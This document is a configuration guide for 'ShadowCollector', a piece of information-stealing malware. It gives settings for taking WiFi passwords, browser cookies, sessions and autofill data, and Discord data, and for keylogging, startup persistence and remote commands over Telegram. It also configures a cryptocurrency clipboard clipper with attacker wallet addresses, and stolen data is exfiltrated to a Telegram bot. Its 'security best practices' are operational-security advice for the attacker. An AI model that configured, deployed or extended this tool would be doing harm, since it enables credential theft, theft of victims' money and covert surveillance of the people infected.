# ⚙️ Configuration Guide - ShadowCollector

Complete reference for all configuration options

## Environment Variables (.env file)

Create a `.env` file in the project root with the following options:

### Telegram Configuration

| Variable | Value | Default | Description |
|----------|-------|---------|-------------|
| `TELEGRAM_TOKEN` | string | "" | Telegram bot token from @BotFather |
| `TELEGRAM_CHAT_ID` | number | "" | Telegram chat/channel ID to send data |
| `SEND_TO_TELEGRAM` | true/false | True | Enable Telegram transmission |
| `ENABLE_TELEGRAM_COMMANDS` | true/false | False | Enable remote command listening |
| `TELEGRAM_COMMAND_CHAT_ID` | number | (same) | Alternative chat for commands |

### Data Collection Settings

| Variable | Value | Default | Description |
|----------|-------|---------|-------------|
| `TAKE_SCREENSHOT` | true/false | True | Capture screenshot |
| `GRAB_WIFI` | true/false | True | Extract WiFi passwords |
| `GRAB_BROWSERS` | true/false | True | Extract browser data |
| `GRAB_DISCORD` | true/false | True | Extract Discord info |

### Feature Toggles

| Variable | Value | Default | Description |
|----------|-------|---------|-------------|
| `ENABLE_CLIPPER` | true/false | True | Monitor & replace clipboard |
| `ENABLE_KEYLOGGER` | true/false | False | Log keystrokes |
| `PERSISTENCE` | true/false | True | Add startup persistence |
| `KEEP_RUNNING` | true/false | False | Keep process alive after collection |

### Testing & Debug

| Variable | Value | Default | Description |
|----------|-------|---------|-------------|
| `TEST_MODE` | true/false | False | Test mode (no Telegram) |
| `DRY_RUN` | true/false | False | Simulate without changes |
| `VERBOSE` | true/false | False | Detailed debug output |
| `TEST_OUTPUT_FILE` | path | test_output.txt | File for test output |

## Configuration Examples

### Minimal Setup (Basics Only)
```env
TELEGRAM_TOKEN=123456:ABC-DEF1234ghIkl-zyx57W2v1u123ew11
TELEGRAM_CHAT_ID=1234567890

TAKE_SCREENSHOT=False
GRAB_WIFI=False
ENABLE_CLIPPER=False
ENABLE_KEYLOGGER=False
```

### Full Coverage
```env
TELEGRAM_TOKEN=123456:ABC-DEF1234ghIkl-zyx57W2v1u123ew11
TELEGRAM_CHAT_ID=1234567890

TAKE_SCREENSHOT=True
GRAB_WIFI=True
GRAB_BROWSERS=True
GRAB_DISCORD=True

ENABLE_CLIPPER=True
ENABLE_KEYLOGGER=True
PERSISTENCE=True
KEEP_RUNNING=False

ENABLE_TELEGRAM_COMMANDS=True
```

### Testing Setup
```env
TELEGRAM_TOKEN=123456:ABC-DEF1234ghIkl-zyx57W2v1u123ew11
TELEGRAM_CHAT_ID=1234567890

TEST_MODE=True
DRY_RUN=False
VERBOSE=True

SEND_TO_TELEGRAM=False
PERSISTENCE=False
```

## Python Configuration (config.py)

Advanced settings in `config.py`:

```python
# Telegram retry settings
TELEGRAM_MAX_RETRIES = 5
TELEGRAM_RETRY_DELAY = 2

# File size limits
MAX_FILE_SIZE = 50 * 1024 * 1024  # 50MB for Telegram
MAX_ARCHIVE_SIZE = 100 * 1024 * 1024  # 100MB total

# Timeout settings
NETWORK_TIMEOUT = 30  # seconds
MODULE_TIMEOUT = 60  # seconds per module

# Browser settings
BROWSER_EXTRACTION_TIMEOUT = 30
EXTRACT_COOKIES = True
EXTRACT_SESSIONS = True
EXTRACT_AUTOFILL = True

# File scanning settings
FILE_SCAN_DEPTH = 3  # Max folder depth
FILE_PATTERNS = ['*.txt', '*.pdf', '*.doc*']
FILE_SIZE_LIMIT = 10 * 1024 * 1024  # 10MB
```

## Telegram Setup

### 1. Create Bot
1. Open Telegram → @BotFather
2. Type `/newbot`
3. Choose name and username
4. Copy token → `TELEGRAM_TOKEN`

### 2. Get Chat ID
```bash
# Send message to bot, then:
curl https://api.telegram.org/bot<TOKEN>/getUpdates

# Find "chat":{"id": <YOUR_ID>}
# Copy ID → TELEGRAM_CHAT_ID
```

### 3. Test Connection
```python
from utils import send_message_to_telegram
send_message_to_telegram("Test message")
```

## Module-Specific Settings

### Clipper Configuration
```python
# In modules/clipper.py
ATTACKER_ADDRESSES = {
    'ethereum': '0x...',
    'bitcoin': 'bc1q...',
    'monero': '4...',
}

MONITOR_DELAY = 0.5  # seconds
REPLACEMENT_DELAY = 2  # seconds
```

### Screenshot Settings
```python
# In modules/screenshot.py
SCREENSHOT_QUALITY = 75  # 0-100
SCREENSHOT_REGION = None  # None = full screen
```

### VPN Detection
```python
# In modules/vpn.py
DETECT_OPENVPN = True
DETECT_WIREGUARD = True
DETECT_CISCO = True
EXTRACT_CONFIGS = True
```

## Security Best Practices

1. **Protect .env file**
   ```bash
   # Set restrictive permissions
   attrib +h .env  # Hide file on Windows
   ```

2. **Use unique bot per deployment**
   - Don't reuse tokens across multiple machines
   - Rotate tokens periodically

3. **Limit Telegram chat**
   - Use private chat, not group
   - Restrict bot permissions in Telegram

4. **Encrypt sensitive data**
   - Use AES-256 for archives
   - Store keys separately

5. **Monitor logs**
   - Check `execution.log` regularly
   - Review Telegram message history

## Environment-Specific Configs

### Development
```bash
TEST_MODE=True
VERBOSE=True
SEND_TO_TELEGRAM=False
DRY_RUN=True
```

### Staging
```bash
TEST_MODE=False
VERBOSE=False
SEND_TO_TELEGRAM=True
PERSISTENCE=False
ENABLE_KEYLOGGER=False
```

### Production
```bash
TEST_MODE=False
VERBOSE=False
SEND_TO_TELEGRAM=True
PERSISTENCE=True
KEEP_RUNNING=False
```

## Troubleshooting Configuration

### Issue: Settings not applied
- Check `.env` syntax (no quotes around values)
- Verify variable names match exactly
- Restart Python after changes
- Check `config.py` for conflicting defaults

### Issue: Wrong values being used
- Print config values: `python -c "from config import *; print(TELEGRAM_TOKEN)"`
- Check environment variable precedence
- Look for hardcoded values in modules

### Issue: Changes not taking effect
- Delete `.pyc` files: `del /s /q *.pyc`
- Clear Python cache: `del /s /q __pycache__`
- Reload modules: restart Python

## Next Steps

- Setup Telegram: Follow "Telegram Setup" section above
- Review usage: [USAGE.md](USAGE.md)
- Check CLI options: `python main.py --help`
